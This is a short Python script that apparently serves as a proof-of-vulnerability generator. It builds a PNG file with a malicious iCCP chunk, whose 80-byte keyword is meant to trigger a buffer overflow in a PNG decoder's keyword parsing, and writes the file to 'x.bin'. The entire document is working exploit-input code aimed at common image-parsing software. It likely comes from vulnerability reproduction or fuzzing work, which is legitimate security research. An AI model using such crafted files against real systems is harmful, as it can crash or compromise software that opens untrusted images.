#!/usr/bin/env python3
import struct
import zlib

def create_png_with_iccp_overflow():
    # PNG file signature
    png_signature = b'\x89PNG\r\n\x1a\n'
    
    # IHDR chunk - minimal 1x1 image
    ihdr_data = struct.pack('>IIBBBBB', 1, 1, 8, 2, 0, 0, 0)  # width=1, height=1, bit_depth=8, color_type=2 (RGB)
    ihdr_crc = zlib.crc32(b'IHDR' + ihdr_data) & 0xffffffff
    ihdr_chunk = struct.pack('>I', len(ihdr_data)) + b'IHDR' + ihdr_data + struct.pack('>I', ihdr_crc)
    
    # Create a malicious iCCP chunk
    # We want to trigger the buffer overflow in the keyword parsing
    
    # Create a keyword that's exactly at the boundary to trigger the vulnerability
    # The keyword needs to be long enough to cause the loop to access out of bounds
    keyword = b'A' * 80  # 80 bytes, just under the 81 limit
    compression_method = b'\x00'  # PNG_COMPRESSION_TYPE_BASE
    
    # Create minimal ICC profile data (compressed)
    # We need at least 11 bytes of compressed data to pass the length check
    fake_icc_profile = b'fake_icc_profile_data' * 10  # Some dummy data
    compressed_profile = zlib.compress(fake_icc_profile)
    
    # Construct iCCP data: keyword + null terminator + compression method + compressed profile
    iccp_data = keyword + b'\x00' + compression_method + compressed_profile
    
    # Calculate CRC for iCCP chunk
    iccp_crc = zlib.crc32(b'iCCP' + iccp_data) & 0xffffffff
    iccp_chunk = struct.pack('>I', len(iccp_data)) + b'iCCP' + iccp_data + struct.pack('>I', iccp_crc)
    
    # IDAT chunk - minimal image data (1x1 RGB pixel)
    # For a 1x1 RGB image, we need 3 bytes (RGB) + 1 filter byte per scanline
    raw_data = b'\x00' + b'\xFF\xFF\xFF'  # Filter byte + white pixel
    compressed_data = zlib.compress(raw_data)
    idat_crc = zlib.crc32(b'IDAT' + compressed_data) & 0xffffffff
    idat_chunk = struct.pack('>I', len(compressed_data)) + b'IDAT' + compressed_data + struct.pack('>I', idat_crc)
    
    # IEND chunk
    iend_crc = zlib.crc32(b'IEND') & 0xffffffff
    iend_chunk = struct.pack('>I', 0) + b'IEND' + struct.pack('>I', iend_crc)
    
    # Combine all chunks
    png_data = png_signature + ihdr_chunk + iccp_chunk + idat_chunk + iend_chunk
    
    return png_data

if __name__ == '__main__':
    pov_data = create_png_with_iccp_overflow()
    with open('x.bin', 'wb') as f:
        f.write(pov_data)
    print(f"Created POV file 'x.bin' with {len(pov_data)} bytes")